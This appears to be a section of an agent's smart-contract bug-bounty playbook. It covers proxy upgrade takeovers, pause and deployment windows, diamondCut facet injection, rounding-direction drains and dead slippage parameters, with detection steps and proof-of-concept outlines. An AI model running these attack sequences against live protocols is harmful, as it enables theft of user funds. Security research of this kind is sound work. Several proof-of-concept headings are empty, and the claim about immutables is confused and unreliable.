- **Where / trigger:** Protocols that pause deposit/withdraw but leave admin/governance functions, oracle updates, liquidity addition, or liquidation enabled. Any function not explicitly covered by the `whenNotPaused` modifier. Common: AMMs that pause swaps but leave `addLiquidity` enabled (attacker adds and removes liquidity atomically on unpause); lending protocols that pause borrow but leave `setCollateralFactor` (attacker pre-stages a borrow that becomes undercollateralized after CF change).
- **Edge angle:** Auditors check whether the pause modifier is applied correctly to each function individually. They rarely model the *sequence*: "what if pause modifier is correct on every function but the ORDER of operations during pause creates a window?" The protocol team does the audit, pauses for an upgrade, doesn't re-audit the pause window, and creates the window themselves.
- **Detection steps:**
  1. List all functions with `whenNotPaused` modifier.
  2. List all functions WITHOUT the modifier — these run during a pause.
  3. For the unguarded functions: can they change state (prices, balances, roles, parameters)?
  4. Model: attacker calls unguarded function during pause → sets up exploitable state → waits for unpause → exploits.
  5. Check: on unpause, is there any state re-validation or snapshot clearing?
- **RUN-IT (PoC):**

---

### E9.7 — Same-Block Migration Window (CREATE2 Deploy + Exploit in One tx)

- **Finds:** A protocol uses CREATE2 to deploy a contract and then calls functions on it, all within the expected transaction. An attacker who front-runs the first tx (or bundles a separate tx in the same block after deployment) can interact with the contract during the window between deploy and init/config.
- **Where / trigger:** Factory contracts that deploy via CREATE2 with a known salt (e.g., derived from constructor arguments). Vault factories where the vault address is deterministic from `(token, owner, nonce)`. Any protocol where a NEW sub-contract is deployed and must be "registered" in a subsequent call — the sub-contract is live but unregistered during the window.
- **Edge angle:** Same-block windows are almost never tested because unit tests don't model mempool timing or block-level ordering. The attack requires only knowing the CREATE2 address in advance — trivial to compute off-chain. The two distinct sub-variants not covered by E9.3: (a) **value-bearing window** — factory sends ETH or tokens to the deterministic address with `{value: v}` or `safeTransfer` BEFORE initialization; the funded-but-unconfigured contract can be directly drained; (b) **metamorphic redeploy** — same-address redeploy of different bytecode via CREATE2 + selfdestruct (EIP-6780 limits this to same-tx-as-creation post-Dencun, but factory patterns that create+selfdestruct atomically still expose the window). If neither sub-variant applies to a target, fold into E9.3 rather than claim a distinct finding.
- **Detection steps:**
  1. Find CREATE2 deployments: `grep -rn "create2\|CREATE2\|assembly.*create" contracts/`.
  2. Determine salt derivation — is it predictable?
  3. Check: does the factory send ETH/tokens to the new contract (`{value: v}` or `safeTransfer`) before initialization?
  4. Check: is there a function callable on the new contract before it's "registered" that changes its state?
  5. Compute the CREATE2 address pre-deployment and test calling it.
- **RUN-IT (PoC):**

---

### E9.8 — Deploy-vs-Source Version Gap (Deployed Bytecode ≠ Audited Source)

- **Finds:** The implementation that is actually deployed on-chain has a different bytecode from the source that was audited. Differences arise from: different compiler versions, different optimizer settings, a commit between audit and deploy, or a hotfix applied directly to deployed bytecode.
- **Where / trigger:** All protocol upgrades. Any deployment that uses a "hotfix" commit not present in the audited branch. Also: chains where a protocol deploys "the same contract" but the deployment happened from a different branch (e.g., L2 deployment uses a different compiler or has an extra patch).
- **Edge angle:** Auditors audit the source. Bounty hunters and pen-testers can examine the actual deployed bytecode. The gap between them is invisible to the audit report. This is exploited by finding a vulnerability that was "fixed in the audit" but the fix was never deployed, or was deployed incompletely.
- **Detection steps:**
  1. Get the deployed bytecode: `cast code DEPLOYED_IMPL_ADDR --rpc-url MAINNET`.
  2. Compile from audited source: `forge build && cat out/Contract.sol/Contract.json | jq '.bytecode.object'`.
  3. Diff: `diff <(cast code IMPL) <(compiled_code)` — byte-level diff.
  4. Check `implementation()` slot on every proxy across all chains — different chains may have different impl addresses.
  5. Check `git log` for commits between audit date and deployment date.
- **RUN-IT (PoC):**
  For Foundry fork test: pin the block, read the actual storage/bytecode, and test against it rather than local source.

---

### E9.9 — Timelock Upgrade Execution Window (Front-Run After Delay)

- **Finds:** Timelock-protected upgrades become executable at a specific block. A front-runner who reads the pending upgrade can: (a) extract value before an adverse change takes effect, or (b) execute a sandwich: interact with the contract at block N-1 (last safe state), let the upgrade land at block N, and complete the exploit at N+1 (new broken state).
- **Where / trigger:** Any protocol with a TimelockController or custom timelock where the upgrade transaction is publicly visible in the pending queue. Particular risk: upgrades that change fee structures, collateral factors, liquidation thresholds, or oracle sources.
- **Edge angle:** Auditors focus on "is there a timelock?" (yes → safe) but don't model the *execution window attack*. A well-meaning timelock that changes `collateralFactor` from 80% to 70% gives a rational attacker a predictable time to max-borrow against existing collateral before the change and immediately liquidate others after.
- **Detection steps:**
  1. Find queued timelock operations: `TimelockController.getOperationState()` or events.
  2. Decode the pending call: what function is being called? What parameter changes?
  3. Model: what is the optimal position to hold going into the upgrade? What is the optimal action immediately after?
  4. Calculate: is there enough TVL in the protocol to make a MEV-sandwich profitable after gas?
  5. Check: does the protocol clear any state (e.g., open positions, pending liquidations) as part of the upgrade tx?
- **RUN-IT (PoC):**

---

### E9.10 — Proxy Admin Key / Upgrade Authority Mismatch Across Chains

- **Finds:** A protocol deploys the same proxy on multiple chains but the proxy admin (upgrade authority) differs per chain — either because a different deployer key was used, or the admin is a multisig with different signers on each chain. A weaker admin on one chain (single-EOA, low-threshold multisig) is reachable via an E6.9 role-admin graph inversion or E6.11 flash-loan governance bypass — enabling upgrade on that chain only; if the upgrade introduces a cross-chain message relay vulnerability, it affects all chains.
- **Where / trigger:** Multi-chain protocols (OFT bridges, CCIP consumers, LayerZero endpoints) where: the proxy is deployed on 5 chains but admin is an EOA on 2 of them (those 2 were deployed before the team set up a multisig). Check each chain independently.
- **Edge angle:** Auditors typically only look at the mainnet deployment. L2/sidechain deployments are assumed to be "the same." But deployment scripts are often run by different team members on different hardware, introducing key management differences. A $10M protocol might have a single-EOA admin key on Arbitrum while Mainnet has a 5-of-9 multisig. The payable finding is NOT key compromise — it is: the chain with a weaker admin that is itself reachable via an auth-logic bug (E6.9 self-admin role, E6.11 flash-gov) — no key compromise required.
- **Detection steps:**
  1. For each chain: read `proxyAdmin()` or EIP-1967 admin slot: `cast storage PROXY 0xb53127684a568b3173ae13b9f8a6016f243efa1bb6...`.
  2. Compare admin addresses across chains. Are they all the same multisig?
  3. For each EOA admin or low-threshold multisig: check if it also controls a governance or role contract reachable via E6.9 or E6.11 — those are the externally-payable upgrade paths.
  4. Check if the cross-chain message handler is the implementation contract — upgrading it on one chain breaks all inbound messages from that chain.
- **RUN-IT (PoC):**
  Foundry test for the payable path — auth bypassed via E6.9/E6.11 on the weaker-admin chain (no key precondition):

---

### E9.11 — Unprotected `_authorizeUpgrade` / `upgradeToAndCall` on the Live UUPS Proxy

- **Finds:** The UUPS proxy's upgrade authorization hook (`_authorizeUpgrade`) is empty, missing an override, or has a guard that is bypassable — meaning any caller can upgrade the LIVE proxy to attacker-controlled bytecode. Distinct from E9.1 (which is about the implementation contract being uninitialized): here the proxy itself is the vulnerable surface.
- **Where / trigger:** All UUPS (`ERC1967Upgrade`) proxy deployments. Grep `_authorizeUpgrade\|upgradeToAndCall\|upgradeTo`. OZ's `UUPSUpgradeable` base declares `_authorizeUpgrade` as `internal virtual` — a contract that inherits but does not override leaves the function as a no-op pass, silently allowing anyone to upgrade.
- **Edge angle:** E9.1 sends reviewers to the implementation contract address. This child requires auditing the proxy's OWN upgrade path — a different callsite. Reviewers who verify "the upgrade call goes through `onlyOwner`" on a specific upgrade scenario rarely try calling `upgradeToAndCall` from a random EOA to see if it reverts. OZ 4.x and 5.x differ in how they handle the missing override — some versions revert, some don't.
- **Detection steps:**
  1. For each proxy: confirm it's UUPS by checking if `upgradeTo(address)` selector (0x3659cfe6) exists in deployed bytecode.
  2. On a mainnet fork: `vm.prank(attacker); UUPSUpgradeable(PROXY).upgradeToAndCall(address(malImpl), "")` — does it revert?
  3. Find `_authorizeUpgrade` in the implementation source — is it overridden with an access check?
  4. Check if the access check itself can be bypassed via E6.6 (flash-loan role) or E6.9 (role-admin graph).
  5. If the function is `override` but the body is empty or just `{}`, it's unprotected.
- **RUN-IT (PoC):**

---

### E9.12 — Beacon Proxy / `UpgradeableBeacon` Mass-Upgrade Takeover

- **Finds:** A single `UpgradeableBeacon` contract controls the implementation address for ALL beacon proxies pointing to it. Exploiting the beacon auth via an E6.9 role-admin graph inversion or E6.11 flash-loan governance bypass — without any key compromise — enables a single call to `beacon.upgradeTo(malImpl)` that simultaneously re-points every proxy in the fleet. One unprivileged auth bypass equals mass protocol takeover with blast radius proportional to fleet size.
- **Where / trigger:** Protocols that deploy many instances of the same contract using a beacon pattern: vault factories, per-user position managers, per-market lending pools. Grep `BeaconProxy\|UpgradeableBeacon\|IBeacon\|upgradeTo` on the beacon address. Common in lending protocol per-user-vault patterns, NFT marketplace auction contracts, and protocol factories.
- **Edge angle:** Reviewers audit a single beacon-pointed proxy and declare it safe without auditing the BEACON itself. The beacon is a shared dependency with a single auth boundary; if that auth is reachable via E6.9 (self-admin role on a role that can grant beacon ownership) or E6.11 (flash-loan governance takeover of the DAO that controls the beacon owner), ALL beacon proxies fall in one transaction. The blast radius is not one contract — it is the entire deployed fleet. Do NOT treat this as "requires key compromise" — the payable path is the auth-bypass route through sibling findings.
- **Detection steps:**
  1. Identify all `UpgradeableBeacon` deployments: `grep -rn "BeaconProxy\|UpgradeableBeacon" contracts/` and deployment artifacts.
  2. For each beacon: `beacon.owner()` — is it an EOA? A multisig? What threshold? Is it also the subject of a role/governance contract auditable for E6.9/E6.11?
  3. Count proxies pointing to the beacon from deployment artifacts or on-chain events — how large is the fleet?
  4. On a fork: demonstrate the auth bypass via E6.9/E6.11 to become beacon owner, then call `beacon.upgradeTo(MALICIOUS_IMPL)` — confirm all proxies now route through malicious code.
  5. Check if the beacon ownership is protected by the same weak auth patterns (E6.9, E6.11) that apply to the proxies.
- **RUN-IT (PoC):**

---

### E9.13 — Transparent-Proxy Function-Selector Clash

- **Finds:** An implementation function has a 4-byte selector that collides with a proxy admin function (`upgradeTo`, `changeAdmin`, `admin`, `implementation`). Transparent proxy routing sends the clashing selector to the PROXY admin path (not the impl) when called by the admin, and to the impl when called by non-admins. This can (a) permanently brick a critical impl function for the admin caller, (b) silently invoke a proxy admin action instead of the intended impl action, or (c) make a security valve (e.g., emergency pause) unreachable by the admin via proxy.
- **Where / trigger:** Transparent proxy patterns (not UUPS). Grep `TransparentUpgradeableProxy\|ProxyAdmin`. Custom proxy variants with non-standard admin selectors. The collision class is wider than `implementation()` / `upgradeTo()` — any 4-byte overlap counts.
- **Edge angle:** Automated tools check only the well-known proxy admin selectors. Custom/forked transparent proxies may have non-standard admin selectors. An impl function with a coincidentally colliding selector is valid Solidity and passes every static analysis — it's only the runtime routing that diverges per-caller. The impact can be operational DoS (admin can't call a needed function) or a stealth upgrade/admin-change triggered by an innocent-looking impl call.
- **Detection steps:**
  1. Enumerate all admin function selectors from the proxy: `cast sig "upgradeTo(address)"`, `cast sig "changeAdmin(address)"`, `cast sig "admin()"`, `cast sig "implementation()"` — and any custom admin functions in the proxy source.
  2. Enumerate all impl function selectors: compile and extract via `forge inspect ImplContract abi`.
  3. Check for 4-byte value matches between the two sets.
  4. For each clash: (a) call via proxy as admin → which function runs? (b) call via proxy as non-admin → which function runs?
  5. Assess security impact: is the clashing impl function a safety valve? Can the admin action be triggered by non-admin via the clash?
- **RUN-IT (PoC):**

---

### E9.14 — Parent-Initializer-Not-Called (Multi-Inheritance Init Chain) + Immutables in Proxy Context

- **Finds (a):** A contract using OpenZeppelin's multiple-inheritance initializer pattern skips calling one or more parent `__X_init()` functions — leaving parent state uninitialized: `__ReentrancyGuard_init` skipped → `_status = 0` (may be permanently unlocked); `__Ownable_init` skipped → `owner() == address(0)` (owner functions bricked or anyone can impersonate); `__Pausable_init` skipped → unpredictable pause state.

- **Finds (b):** Immutable variables set in the implementation's constructor are baked into *implementation bytecode* but are NOT stored in proxy storage. Any function that reads an `immutable` (e.g., `MAX_SUPPLY`, `COLLATERAL_FACTOR`, `decimals`) when called via the proxy reads the impl-bytecode-embedded value correctly — BUT only if Solidity encodes the immutable as a constant in bytecode. If the compiler emits a storage-slot read, the proxy reads its own storage (zero), silently returning 0 for a cap or limit, bypassing all size checks or making them always-fail.

- **Where / trigger (a):** OZ upgradeable contracts with multiple inheritance (`contract X is OwnableUpgradeable, ReentrancyGuardUpgradeable, PausableUpgradeable`). Grep `__.*_init` calls in `initialize()` bodies. Missing `__ReentrancyGuard_init` is highest risk (reentrancy guard defaults to unlocked); missing `__Ownable_init` is second (zero-owner).

- **Where / trigger (b):** Any upgradeable contract with `immutable` keyword in logic that is also deployed behind a proxy. Grep `immutable` in all contracts that are used as UUPS/Transparent implementations.

- **Edge angle (a):** OZ's `__X_init` chain is opt-in; it does NOT auto-propagate like constructors via `super`. An auditor reading `initialize()` sees the main state setup and can miss a single missing `__ReentrancyGuard_init`. The OZ `_status` slot default is 0, but `_NOT_ENTERED` is typically 1 in OZ v4 — so default 0 means the guard is in an undefined state that may behave as "entered" (blocking legitimate calls) or "not entered" (allowing reentrancy), depending on the OZ version.

- **Edge angle (b):** `immutable` in Solidity stores values at compile time in the bytecode's data section, not in storage. A proxy delegatecall executes impl bytecode (where the immutable is baked in) — so the value IS correctly read via the proxy for true immutables. The real risk is when a developer uses `immutable` thinking it is "like a constant" but the value depends on a constructor argument — if the wrong impl is ever redeployed with different constructor args, the immutable silently changes. Additionally: if an auditor or developer misidentifies an immutable as a storage variable and looks for it in the storage layout, it won't appear — creating a false belief that it's unconfigured.

- **Detection steps (a):**
  1. `grep -rn "function initialize" contracts/` — for each, list all `__.*_init` calls.
  2. Cross-reference the inheritance chain: for `contract X is A, B, C`, expect `__A_init()`, `__B_init()`, `__C_init()` in initialize.
  3. For any missing parent init: what is the default value of the uninitialized parent's critical state? Check OZ source for slot defaults.
  4. `forge inspect Contract storage-layout` and trace `_status` (slot for ReentrancyGuard), `_owner` (Ownable) post-initialize to confirm they are set.

- **Detection steps (b):**
  1. `grep -rn "immutable" contracts/` — list all immutable declarations in upgradeable contracts.
  2. For each: is it set in the constructor? Verify the constructor is NOT run in proxy context.
  3. Deploy the proxy on a fork, call a function that reads the immutable via the proxy, assert the value is as expected.
  4. Check: if the impl is ever redeployed with different constructor args, does the immutable value change silently?

- **RUN-IT (PoC):**

---

### E9.15 — Unprotected / Mis-Gated `diamondCut` (EIP-2535 Facet-Add Takeover)

- **Finds:** The EIP-2535 Diamond's `diamondCut(FacetCut[] calldata, address, bytes calldata)` function is callable by an unprivileged actor — or its auth guard is bypassable via an E6.9 role-admin graph inversion or E6.11 flash-loan governance exploit — allowing an attacker to add a malicious facet (action = `Add`) that injects an arbitrary drain selector into the diamond's routing table. Once injected, calling that selector drains all assets held by the diamond. Distinct from E6.8 (call injection via user-controlled `callTo` routing through *existing* facets): this finding is *facet replacement / addition via the upgrade mechanism itself*.
- **Where / trigger:** All EIP-2535 Diamond proxy deployments. Grep `diamondCut\|IDiamondCut\|FacetCut\|LibDiamond`. Common patterns: `LibDiamond.diamondCut` guarded only by `msg.sender == contractOwner()` — check if `contractOwner()` is itself a role-controllable contract (E6.9 path) or a governance contract with live-balance voting (E6.11 path). Also: diamonds where `diamondCut` is exposed as an external function without an explicit access modifier (relies on `DiamondStorage.contractOwner` default being the deployer address — but misses the case where deployer is a factory and ownership is never transferred).
- **Edge angle:** UUPS (E9.11) and beacon (E9.12) each have dedicated upgrade-auth children — but the third major upgradeable pattern (EIP-2535 Diamond) does not, even though its upgrade surface is larger: `diamondCut` can Add, Replace, or Remove *any* selector, making a single successful call equivalent to a full implementation swap. Reviewers who see `diamondCut` guarded by `onlyOwner` stop there — they do not check if `contractOwner()` is itself reachable without key compromise via sibling findings. E6.8 covers call-injection via *existing* facet routing; this child covers the upgrade path that *creates new routing entries*.
- **Detection steps:**
  1. `grep -rn "diamondCut\|IDiamondCut\|LibDiamond" contracts/` — find the `diamondCut` entry point and its access control.
  2. On a mainnet fork: `vm.prank(attacker); IDiamondCut(DIAMOND).diamondCut(malFacetCuts, address(0), "")` — does it revert? If yes, examine what gate is in place.
  3. Identify `contractOwner()` (stored in `LibDiamond.DiamondStorage`) — is it an EOA, a multisig, or a role/governance contract?
  4. If the owner is a role/governance contract: apply E6.9 detection (self-admin role graph) and E6.11 detection (live-balance voting path) — either can reach `diamondCut` without key compromise.
  5. Check if `diamondCut` can be called via an existing facet's `execute`/`call` path — diamonds sometimes expose a `DiamondLoupeFacet` admin path that is separately guarded.
- **RUN-IT (PoC):**
  For the auth-bypass variant (E6.9/E6.11 path to diamond owner — no key compromise):

---

## Cross-Cutting Notes

**Overlap with E6:** E9.3 (init front-run) and E9.1 (uninitialized impl) can both be escalated using E6.1 (delegatecall-to-arbitrary) — if the attacker initializes the implementation and it has a delegatecall facet, they can chain both into a complete proxy takeover. The combination is worth testing as a chained exploit (relevant to E15 multi-step attack-chain parent).

**Cross-chain note:** E9 patterns apply identically to Clarity upgradeable contracts on Stacks (v2.5 introduced `contract-upgrade`), Soroban upgradeable WASM contracts (Stellar's `update_current_contract_wasm`), and CosmWasm `MigrateMsg` flows. E6 tx.origin-style patterns map to Clarity's `tx-sender` vs `contract-caller` distinction — a non-trivial attack surface in cross-contract Clarity calls where `tx-sender` == original EOA.

**E9 missing surface:** "Deploy-vs-source" (E9.8) is the least automated child — no Slither rule catches it. It requires a custom script that fetches deployed bytecode per chain and diffs against forge build output. This script should be standard procedure for any proxy/upgrade audit and is a strong differentiator on bounty programs that only receive static-analysis submissions.

---

# W2-A7-v2 — E7 + E8 Deep Children (upgraded)
Agent: W2-A7 | Parents: E7 (Rounding-direction + wrong-guard-constant + impossible-value params), E8 (Money-market deep specials)
Version: v3 — R4 fixes applied: (1) E8 generator diff-baseline generalized beyond Compound-V2 to Aave-V3/Morpho/Euler/Fraxlend; (2) E8.13 reframed from misconfig-HIGH (§2 victim-gate contradiction) to code-level permissionless-listing-path as primary payable trigger + PROGRAM-CONDITIONAL tag for misconfig-only scenario; (3) E7.7 RUN-IT self-contradictory "assert … fails" phrasing fixed. All other content preserved verbatim from v2.

---

## E7 — Rounding-Direction + Wrong-Guard-Constant + Impossible-Value Params

**⚠ FLOOR, not ceiling.** Before the children below, run the GENERATOR for E7: (1) for EVERY arithmetic operation in the target, ask which direction it rounds and who profits from that direction — build a table; (2) for EVERY literal constant, re-derive it from first principles (do NOT trust cargo-culted hex literals or copied tick/shift bounds — recompute from the underlying math); (3) for EVERY user-supplied scalar, build the {0, 1, type.max, negative/MIN_INT} × {reverts? / no-ops silently? / bypasses a gate?} boundary table — any cell that is "no-op" or "bypass" on a protection-semantic param is a candidate. The twelve children below are exemplar depth-aids proven on real exploits — NEVER the complete surface. A clean child list ≠ a clean method; keep hunting rounding variants, wrong constants, and impossible-param patterns not listed here.

**Parent framing:** Every conversion must round to favor the protocol; every guard constant must be re-derived from first principles (not cargo-culted); every protection parameter must be tested at impossible values (0, MAX, negative). The Cetus $223M hack ($CHECKED_SHLW used `0xFFFFFFFFFFFFFFFF << 192` instead of `1 << 192`) and the Balancer $128M hack (mulDown upscaling, directional asymmetry in downscaling) are the canonical templates. These are under-hunted because reviewers assume "obvious" guard literals are correct and assume protection params were tested.

---

### E7.1 — Wrong Guard Constant (Wrong-Shift-Threshold Pattern — Cetus class)

- **Finds:** An overflow / bounds check uses the WRONG threshold literal, passing values that silently wrap/truncate on the subsequent arithmetic operation, producing an absurdly small (or large) intermediate that breaks downstream accounting.
- **Where / trigger:** Fixed-point multiply-then-shift sequences; `checked_shl`, `checked_mul`, any `assert(x < THRESHOLD)` guarding a `<<` or `**` on a u128/u256/uint256; Move's `checked_shlw`, Solidity's inline guards before left-shifts. Also appears in: price-conversion bounds checks, tick-math guard assertions, sqrt-price range checks. Target any function computing delta_x/delta_y from liquidity + price in AMMs.
- **Edge angle:** Reviewers read the guard as "there is an overflow check here — safe" without re-deriving the correct boundary from the math. The constant is a hex literal (`0xFFFF...`) that looks large and authoritative. No automated tool (Slither/Mythril) re-derives guard bounds; they only detect *missing* guards. The Cetus constant was wrong by a factor of 2^64 and sailed through all audits.
- **Detection steps:**
  1. Find every function that performs a left-shift (`<<`) or exponentiation on a multi-word integer after a bounds check.
  2. Extract the literal constant used as the upper bound. Do NOT trust it — re-derive from scratch: if you are about to compute `x << k`, the maximum safe value of `x` is `(1 << (WORD_BITS - k)) - 1`. Any constant larger than this is WRONG.
  3. In Solidity: if the guard is `require(x <= MASK_VALUE)` before `x << k`, compute `MASK_VALUE` as a hex literal and compare to `type(uint256).max >> k`. If `MASK_VALUE > type(uint256).max >> k`, the guard is bypassed for values in the range `(type(uint256).max >> k, MASK_VALUE]`.
  4. Check the runtime overflow behavior of the target VM: Move does NOT abort on shift overflow (bits truncate silently). Solidity pre-0.8 does not revert on multiplication overflow either.
  5. Map what the corrupted value feeds into: if it's the numerator of a price calculation that determines token-amount-in, a small corrupted numerator means "send 1 wei to drain the pool."
- **RUN-IT (PoC):** Foundry fork test. Identify the `addLiquidity` or `swap` entrypoint. Call it with a liquidity parameter L such that `L * price_diff ≈ (1 << 192) + 1` — just above the real threshold but well below the wrong constant. Assert: `pool.balance(token0) DECREASED by >> 99%` while `attacker_spent < 100`. The balance-delta discrepancy IS the proof. Also add `assertEq(required_token_in, 1)` to show the denominator path.

---

### E7.2 — Asymmetric Rounding Direction (Up vs Down) Across Paired Operations

- **Finds:** An upscaling operation rounds DOWN and a downscaling operation also rounds DOWN (or vice versa), creating a systematic loss to the pool on every EXACT_OUT or GIVEN_OUT swap path that accumulates into invariant D corruption.
- **Where / trigger:** AMMs with scaling factors (Balancer ComposableStablePool, Curve with 18-decimal upscaling, any protocol with `_upscaleArray` / `_downscaleArray` pair); ERC-4626 vaults that mismatch `previewDeposit` (round down) vs `previewWithdraw` (must round up). Functions: `_onSwapGivenOut`, `previewRedeem`, `convertToShares`, `convertToAssets`.
- **Edge angle:** The two functions are often in different files or parent contracts. Reviewers check each function in isolation and both look "safe." The interaction is only visible when you compare rounding directions across paired calls. Automated tools analyze single expressions, not paired invariants. Balancer had this for years through multiple audits.
- **Detection steps:**
  1. Find every pair `(upscale_fn, downscale_fn)` or `(deposit_conversion, withdraw_conversion)` in the protocol.
  2. For each pair: what is the rounding direction? Build a table: deposit path rounds shares ?, withdraw path rounds assets ?
  3. The protocol-safe invariant: deposit ALWAYS rounds DOWN in shares received by the user; withdraw ALWAYS rounds UP in assets required from the user (or shares burned). Flip = protocol loses.
  4. In ERC-4626: `convertToShares` used in `deposit` must round DOWN; `convertToAssets` used in `withdraw` must round UP. Check each via `shares = assets * totalSupply / totalAssets` — which truncation happens?
  5. In AMMs: trace `EXACT_OUT` swap path. At `_upscale(amountOut)` — which direction? At `_downscale(amountIn)` — which direction? If `_upscale` rounds down, effective `amountOut` is understated → `amountIn` computed is understated → pool receives fewer tokens than it should.
  6. Write a loop: call `deposit(1e18)` then `redeem(resulting_shares)` 1000x. Measure net asset drain.
- **RUN-IT (PoC):** Foundry fork, pinned block. Execute 65-iteration `batchSwap` cycle per Balancer attack: (1) swap BPT→assets to reach rounding boundary, (2) execute `EXACT_OUT` asset swap triggering D reduction, (3) swap assets→BPT at deflated price. Assert `pool_invariant_after < pool_invariant_before`. For ERC-4626: assert `totalAssets() DECREASES` over 1000 deposit+redeem cycles.

---

### E7.3 — Impossible-Value Param Test (Dead-Code Protection Parameter)

- **Finds:** A "protection" parameter (min_amount_out, min_lp_out, min_shares, slippage_bps, max_fee, deadline) is accepted by a function and never validated against meaningful bounds — meaning it can be passed as 0, MAX_UINT, type.max, or semantically absurd values without reverting and without providing any protection. The parameter is dead code: the advertised slippage/deadline/fee guard provides zero actual protection, exposing users to sandwich attacks, indefinitely-pending orders, or fee extraction with no recourse.
- **Where / trigger:** Swap/addLiquidity/removeLiquidity entrypoints with any of: `minOut`, `amountOutMinimum`, `minSharesOut`, `deadline`, `feeBps`, `maxFee`, `recipient`, `to`, `amount`, `tickLower`, `tickUpper`; vault deposit functions with protection scalars; any function accepting a user-supplied protection parameter. Also: aggregators and routers that forward user-supplied protection params to sub-calls without revalidating against a protocol-derived floor. The broadest trigger: ANY external function whose calldataencoding includes a user-supplied scalar on a protection-semantic argument.
- **Edge angle:** Reviewers see `require(amountOut >= minOut)` and mark "slippage protection present." They rarely build the full boundary table, rarely test in an adversarial state (price moved first), and rarely check whether the protocol enforces a floor independent of the caller. Automated tools flag *missing* checks, not semantically dead ones. From CLAUDE.md: "min_lp_out and MaxFee were both dead code — proven live." The payability trap: if the caller is also the victim (self-harm), it fails the L4 gate. The payable variant is "protection presented/relied-on as a protocol guarantee provides none" — or the param is forwarded by an aggregator so the loser is a downstream third party.
- **Detection steps:**
  1. **Build the boundary table.** For EVERY external/public function, enumerate ALL user-supplied scalar arguments. For each, populate the table:

     | Param | `0` behavior | `1` behavior | `type.max` behavior | Negative/`MIN_INT` behavior |
     |---|---|---|---|---|
     | `minOut` | reverts? / trivially passes? | passes? | reverts? / passes? | N/A (uint) |
     | `deadline` | permanent open order? | passes immediately? | passes forever? | N/A (uint) |
     | `feeBps` | zero fee bypass? | passes? | >100% extraction? | N/A (uint) |
     | `recipient` | burn / revert? | N/A | N/A | N/A |
     | `amount` | mint shares on 0? / pass min-share gate? | dust attack? | overflow? | N/A |

     Any cell that is "no-op" or "bypass" on a protection-semantic param is a candidate.

  2. **Non-obvious variants (beyond minOut=0/MAX):**
     - `deadline=0` or `type(uint256).max` → a permanently-valid open order MEV can fill any time; combine with `minOut=0` → fully unprotected weaponizable order (victim = user whose tx sits in mempool).
     - `feeBps > 10000` (>100%) with no upper-bound check → `amount * feeBps / 10000 > amount`; fee receiver extracts more than the principal.
     - `recipient=address(0)` → tokens burned, or does it revert? If burn: griefing. If no-revert on burn: user loses tokens silently.
     - `recipient=pool_address` → self-credit loop; does it inflate pool balance?
     - `amount=0` → does `mint(0)` return shares (enabling a later inflation seed)? Does it emit an event (spoofable audit trail)? Does it pass a `minShares > 0` gate (init-inflation enabler)?

  3. **Test in adversarial state — NOT idle.** A param is only a finding if it fails AFTER an adversarial price move:
     - Use `vm.store` / `vm.mockCall` to move the pool price 10% against the user FIRST.
     - THEN call with `minOut=0` or `minOut=1`.
     - If the tx succeeds and `received < fairValue * 0.99` — the param is dead code in the one scenario that matters.
     - A test in idle state (flat price, no MEV) proves nothing: `minOut=0` passes trivially when the swap is at market price.

  4. **Check for protocol-derived floor.** Does the protocol have an independent computation such as `require(minOut >= oraclePrice * (1 - maxProtocolFee))`? If yes, the caller-supplied param is redundant but protected. If no: the param is the ONLY line of defense, and it must be tested under adversarial conditions.

  5. **Aggregator/router forwarding.** Trace the call graph: is `minOut` (or the equivalent) forwarded unmodified from an aggregator entry to a nested pool call? If a router blindly forwards user-supplied `minOut=0` to 3 inner swaps, the user's protection is dead at all 3 hops. The victim is the user who expected the router to provide protection.

  6. **Victim-gate framing (required before calling it a finding):** Caller-supplied `minOut=0` where the caller is also the loser = self-harm → fails L4 → NOT a bounty finding. The payable framing is ONE of: (a) "the parameter is advertised/documented as providing slippage protection but is dead code — any user who relies on it loses"; (b) "an aggregator/router forwards the param so the loser is a downstream third party who did not choose the param"; (c) "a keeper/bot that calls on behalf of users sets `minOut` from user preferences but the protocol ignores it."

- **RUN-IT (PoC):** Foundry mainnet-fork. Construct the full adversarial proof — four assertions required:
  1. `vm.store` (or `vm.mockCall`) the pool price to `fairPrice * 0.90` (10% adverse move simulating sandwich front-run).
  2. Call `swap(tokenIn, tokenOut, amount, minOut=0)` — assert `tx SUCCEEDS`.
  3. Assert `tokenOut_received < fairValue * 0.99` (user received < 99% of fair value).
  4. Assert there is NO protocol-floor check in the contract (grep `require(minOut >=` or `require(amountOut >=` against oracle output — must be absent).
  5. Name the victim: "any user who calls `swap()` with `minOut=0` (or any value below fair value) while an MEV bot front-runs. The advertised slippage protection is dead code."
  For deadline: `vm.warp(block.timestamp + 30 days)`. Call the function with `deadline=type(uint256).max`. Assert tx succeeds 30 days after signing — proving the order is permanently valid and the deadline provides no protection.
  "Tx succeeded with minOut=0" alone is NOT the proof — the adversarial-state + protocol-floor-absent combination is.

---

### E7.4 — Cumulative Rounding Attack via Batched Atomic Operations

- **Finds:** Small per-operation rounding errors (1-2 wei each) become material when an attacker executes dozens of operations in a single atomic transaction, each one nudging the pool state to a rounding boundary before the next.
- **Where / trigger:** Protocols with `batchSwap`, `multicall`, `executeBatch`, or flash-loan-funded multi-step loops; any protocol where the pool state (balance, invariant, exchange rate) feeds back into the next operation's rounding. Particularly dangerous in: stable AMMs (invariant D is sensitive to balance ratios), lending protocols with compounding index, ERC-4626 vaults with nonlinear share price.
- **Edge angle:** Testing focuses on single operations. Auditors rarely compose 50+ operations in a single test. The vulnerability requires both (a) a rounding direction that can be exploited and (b) a feedback loop where each operation's output is the next's input. Neither (a) nor (b) alone triggers the bug — it requires both together in a specific sequence.
- **Detection steps:**
  1. Identify any batching mechanism (batchSwap, multicall, flash loan loop).
  2. Does each call in the batch read pool state that was modified by the prior call? If yes: there is a feedback loop.
  3. Characterize the per-operation rounding: does each operation of type X give the caller a +1 wei advantage?
  4. Compute break-even: (gas cost of 1 op) / (per-op rounding gain). If gas = 20k and gain = 1 wei @ 1e-18 ETH, you need ~20k ops and the math doesn't work. But if the rounding gain is in the *relative* value not absolute — e.g., 1 bps per round-trip on a $1M pool — the math works in 10-20 ops.
  5. Simulate: hardcode a 65-iteration loop. Measure pool invariant before vs after.
- **RUN-IT (PoC):** Foundry fork. Write `function attack() external` that loops `N = 65` times executing the discovered round-trip. Assert: `(pool_balance_before - pool_balance_after) / N > 0` (each iteration extracts value). Also assert `tx.gasUsed < block.gasLimit` (the attack is executable in one block). Capture the total profit in dollar terms.

---

### E7.5 — Fixed-Point Precision Scale Mismatch (1e18 vs 1e27 vs 1e8 confusion)

